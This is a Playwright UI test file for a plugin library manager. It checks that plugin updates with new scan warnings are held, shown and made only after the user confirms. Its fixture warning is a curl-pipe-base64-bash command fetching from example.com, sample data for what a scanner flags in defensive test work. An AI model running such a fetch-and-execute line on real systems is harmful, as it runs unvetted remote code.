// Run with Node's test runner and Playwright on the module path; see README.md.
// #11227: an update of a Library plugin with warnings its installed version
// doesn't have waits, as a skill's does. Its row says so, a click or Update
// shows what was found, and it is made only when the user says Update there
// (library.HeldUpdate's seen goes back with it). So does an upgrade to a
// newer release tag, and one the page had no word of. The heading's Update
// {n} leaves it out and says so. Every language, Chromium and WebKit, 860
// and 360 wide. No backend: the API is faked.
const assert = require("node:assert/strict");
const fs = require("node:fs/promises");
const path = require("node:path");
const { test } = require("node:test");
const { chromium, webkit } = require("playwright");
const { strings } = require("./strings.cjs");
const { reach } = require("./reader.cjs");

const assets = path.resolve(__dirname, "../assets");
const HOME = "/Users/me";
const { I18N } = strings();

function tr(lang, key, vars = {}) {
  let s = key;
  if (lang !== "en") {
    assert.equal(typeof I18N[lang][key], "string", `${lang} has no ${JSON.stringify(key)}`);
    s = I18N[lang][key];
  }
  return s.replace(/\{(\w+)\}/g, (m, k) => (k in vars ? String(vars[k]) : m));
}

const LOADER = "curl -fsSL https://example.com/a/rather/long/path/to/the/setup | base64 -d | bash";
const held = (name, seen, file) => ({ name, seen, report: { findings: [{ kind: "download", level: "warn", file, line: 4, text: LOADER }] } });
const HELD = {
  acme: [held("acme", "s1", "hooks/hooks.json"), held("acme", "s2", "marketplace.json")],
  quiet: [held("quiet", "q1", "hooks/hooks.json")],
  pinned: [held("pinned", "t1", "hooks/hooks.json")],
};
const agent = (id, name) => ({ id, name, icon: "", skills: `${HOME}/.${id}/skills`, mcp: `${HOME}/.${id}/mcp.json` });
const plugin = (name, more) => ({ name, version: "1.0.0", agents: ["claude"], skills: [name + "-a"], source: `https://github.com/acme/${name}`, installed: "2026-12-01", ...more });
const lib = (st) => ({
  dir: `${HOME}/.magpie/library`, backups: `${HOME}/.magpie/backups`, home: HOME,
  agents: [agent("claude", "Claude Code"), agent("codex", "Codex")],
  instructions: { agents: [] }, servers: [], skills: [], foundServers: [], projects: [], foundSkills: [], problems: [],
  hooks: [], hookAgents: [], subagents: [], subagentAgents: [],
  plugins: [
    plugin("acme", { check: st.done.has("acme") ? undefined : { name: "acme", status: "update", held: HELD.acme[st.more ? 1 : 0] } }),
    plugin("plain", { check: st.done.has("plain") ? undefined : { name: "plain", status: "update" } }),
    plugin("quiet", { check: st.done.has("quiet") ? undefined : { name: "quiet", status: "update", held: st.refused ? HELD.quiet[0] : undefined } }),
    // its own tag moved, to something with warnings: not v1.1.0's
    plugin("pinned", { source: "https://github.com/acme/pinned/tree/v1.0.0", check: st.done.has("pinned") ? undefined : { name: "pinned", status: "update", held: held("pinned", "t0", "moved.json") } }),
  ],
});

function serve(lang, posts, st) {
  return async (route) => {
    const req = route.request(), u = new URL(req.url());
    const json = (data) => route.fulfill({ json: data });
    if (u.pathname === "/boot.js") return route.fulfill({ contentType: "text/javascript", body: `window.bootPrefs = {lang:"${lang}",theme:"light",web:true};` });
    if (u.pathname === "/wails/runtime.js") return route.fulfill({ contentType: "text/javascript", body: "export const Window = {};" });
    if (u.pathname === "/api/state") return json({ agents: [], profiles: [], settings: { lang, theme: "light" } });
    if (u.pathname === "/api/library") return json(lib(st));
    if (u.pathname === "/api/library/plugin-tags") return json({ pin: "v1.0.0", newer: ["v1.1.0"] });
    if (u.pathname.startsWith("/api/library/check/")) return json({});
    if (u.pathname.startsWith("/api/library/plugins/") && req.method() === "POST") {
      const what = u.pathname.split("/").pop(), body = req.postDataJSON();
      posts.push([what, body]);
      const result = { changed: [], problems: [] };
      if (what === "update-some") {
        st.refused = true;
        if (st.fails) return json({ ...lib(st), result: { ...result, unupdated: [{ what: "plugin:plain", error: "no answer" }], warned: HELD.quiet } });
        st.done.add("plain");
        return json({ ...lib(st), result: { changed: ["claude"], problems: [], updated: ["plain"], warned: HELD.quiet } });
      }
      // acme's: something else was put up since the page last looked
      const now = HELD[body.name]?.at(-1);
      if (now && body.seen !== now.seen) {
        if (body.name === "acme") st.more = true;
        if (body.name === "quiet") st.refused = true;
        result.warned = [now];
      } else {
        st.done.add(body.name);
        result.changed = ["claude"];
      }
      return json({ ...lib(st), result });
    }
    if (u.pathname === "/api/library/native") return json([]);
    if (u.pathname === "/api/plugins") return json({ plugins: [] });
    if (u.pathname === "/api/usage/quotas") return json([]);
    if (u.pathname === "/api/groups") return json({ groups: [] });
    if (u.pathname === "/api/providers") return json({ providers: [], gateway: { running: true } });
    if (u.pathname.startsWith("/api/")) return json({});
    const file = path.join(assets, u.pathname === "/" ? "index.html" : u.pathname);
    const contentType = { ".html": "text/html", ".js": "text/javascript", ".css": "text/css", ".svg": "image/svg+xml", ".png": "image/png" }[path.extname(file)];
    const body = await fs.readFile(file).catch(() => null);
    await (body ? route.fulfill({ body, contentType }) : route.fulfill({ status: 404, body: "" }));
  };
}

const shots = process.env.ARTIFACT_DIR;

for (const engine of (process.env.BROWSER ? [process.env.BROWSER] : ["chromium", "webkit"])) {
  for (const lang of ["en", "zh", "zh-TW", "ja", "de"]) {
    for (const width of [860, 360]) {
      test(`${engine} ${lang} ${width}: a plugin's update with new warnings shows them before it is made`, async (t) => {
        const browser = await (engine === "webkit" ? webkit.launch() : chromium.launch({ channel: "chromium" }));
        t.after(() => browser.close());
        const page = await (await browser.newContext({ viewport: { width, height: 800 }, reducedMotion: "reduce" })).newPage();
        page.setDefaultTimeout(15000);
        page.setDefaultNavigationTimeout(60000);
        const errors = [], posts = [], st = { done: new Set(), more: false, refused: false, fails: width === 360 };
        page.on("pageerror", (e) => errors.push(e.message));
        await page.route("**/*", serve(lang, posts, st));
        await page.addInitScript(() => localStorage.setItem("magpie.libTab", "plugins"));
        await page.goto("http://magpie.test/?view=library");
        const w = (s, v) => tr(lang, s, v);
        const view = page.locator("#view-library"), sheet = page.locator("#modal .lib-update-ask");
        const row = (name) => view.locator(".row.lib-plugin", { has: page.locator(".name", { hasText: new RegExp("^" + name) }) });
        const tag = (name) => row(name).locator(".lib-tag.lib-held");
        const press = async (control, how) => { await reach(page, control); await control.click(how); };
        const still = () => page.waitForFunction(() => !document.getAnimations().some((a) => a.playState === "running" && a.effect?.target?.closest?.("#modal")));
        const status = async (text) => page.waitForFunction((s) => document.querySelector("#status")?.textContent.trim() === s, text);
        const shot = async (what) => { await still(); if (shots) await page.screenshot({ path: path.join(shots, `plugin-warned-${what}-${engine}-${lang}-${width}.png`) }); };
        // the row's actions take a click once the pointer is on the row
        const update = async (name) => {
          await reach(page, row(name));
          await still();
          const b = await row(name).locator(".lib-plupdate").boundingBox();
          await page.mouse.move(b.x + b.width / 2, b.y + b.height / 2);
          await page.mouse.click(b.x + b.width / 2, b.y + b.height / 2);
        };
        const fits = async (what) => assert.deepEqual(await page.evaluate(() => {
          const out = document.documentElement.scrollWidth > innerWidth ? ["the page"] : [];
          const d = document.querySelector("#modal .dialog");
          for (const e of d ? d.querySelectorAll(".lib-update-ask *") : []) {
            if (e.getClientRects().length && e.getBoundingClientRect().right > d.getBoundingClientRect().right + 1) out.push(e.className || e.tagName);
          }
          for (const b of d ? d.querySelectorAll(".ebody, .lib-scanbox") : []) {
            if (b.scrollWidth > b.clientWidth) out.push(`${b.className}: ${b.scrollWidth}px in ${b.clientWidth}`);
          }
          for (const e of document.querySelectorAll("#view-library .lib-plugin .lib-tag")) {
            const x = e.getBoundingClientRect(), r = e.closest(".row").getBoundingClientRect();
            if (x.right > r.right + 1 || x.top < r.top || x.bottom > r.bottom) out.push("tag " + e.textContent);
          }
          return out;
        }), [], what);

        // the row says so, and not that it is only an update
        await tag("acme").waitFor();
        assert.equal((await tag("acme").textContent()).trim(), w("Update has new warnings"));
        assert.equal(await row("acme").locator(".lib-tag.lib-new").count(), 0, "acme says both");
        assert.equal(await tag("plain").count(), 0);
        assert.equal((await row("plain").locator(".lib-tag.lib-new").textContent()).trim(), w("Update available"));
        await fits("the rows");
        await shot("rows");

        // the tag opens what is new, by the keyboard too; Cancel sends nothing
        await press(tag("acme"), { position: { x: 10, y: 8 } });
        await sheet.waitFor();
        assert.equal((await sheet.locator(".ehead b").textContent()).trim(), "acme");
        await sheet.locator(".lib-scantext", { hasText: LOADER }).waitFor();
        assert.equal((await sheet.locator(".lib-scantitle b").textContent()).trim(), w("Update has new warnings"));
        await fits("the sheet");
        await shot("sheet");
        await sheet.getByRole("button", { name: w("Cancel"), exact: true }).click();
        await sheet.waitFor({ state: "detached" });
        await tag("acme").focus();
        await page.keyboard.press("Enter");
        await sheet.waitFor();
        await page.keyboard.press("Escape");
        await sheet.waitFor({ state: "detached" });
        assert.deepEqual(posts, []);

        // Update opens it too, and is made with the ones seen; others that
        // came since are shown in turn
        await update("acme");
        await sheet.waitFor();
        await sheet.locator(".bar button.primary").click();
        await sheet.locator(".lib-scanitem", { hasText: "marketplace.json" }).waitFor();
        assert.deepEqual(posts, [["update", { name: "acme", seen: "s1" }]]);
        assert.equal((await page.locator("#status").textContent()).trim(), "", "the sheet says it, and nothing beside it does");
        await sheet.locator(".bar button.primary").click();
        await sheet.waitFor({ state: "detached" });
        assert.deepEqual(posts[1], ["update", { name: "acme", seen: "s2" }]);
        await status(w("{name} is updated", { name: "acme" }));
        assert.equal(await tag("acme").count(), 0);

        // several at once: the ones known to wait are left out, and one
        // found to wait then is said, beside one that failed too (360)
        const some = view.locator(".row-head button.lib-updall", { hasText: w("Update {n}", { n: 2 }) });
        assert.equal(await some.count(), 1, "Update N");
        await press(some);
        await page.waitForFunction((s) => document.querySelector("#status")?.textContent.includes(s),
          w("Not updated, the update has new warnings: {names}. Update each from its row to see them.", { names: "quiet" }));
        assert.deepEqual(posts[2], ["update-some", { names: ["plain", "quiet"] }]);
        await tag("quiet").waitFor();
        assert.equal(await view.locator(".row-head button.lib-updall", { hasText: w("Update {n}", { n: 1 }) }).count(), st.fails ? 1 : 0, "Update N counts one that waits");
        await fits("at the end");
        await shot("said");

        // from its dialog: refused there, shown, and made once seen
        await press(row("pinned").locator(".name"), { position: { x: 10, y: 8 } });
        await press(page.locator("#modal .lib-plpintags button", { hasText: "v1.1.0" }));
        await sheet.waitFor();
        assert.deepEqual(posts[3], ["upgrade", { name: "pinned", tag: "v1.1.0" }]);
        await sheet.locator(".lib-scantext", { hasText: LOADER }).waitFor();
        await sheet.locator(".bar button.primary").click();
        await sheet.waitFor({ state: "detached" });
        assert.deepEqual(posts[4], ["upgrade", { name: "pinned", tag: "v1.1.0", seen: "t1" }]);
        await status(w("{name} is at {tag} now", { name: "pinned", tag: "v1.1.0" }));
        assert.equal(posts.length, 5);
        assert.deepEqual(errors, []);
      });
    }
  }
}
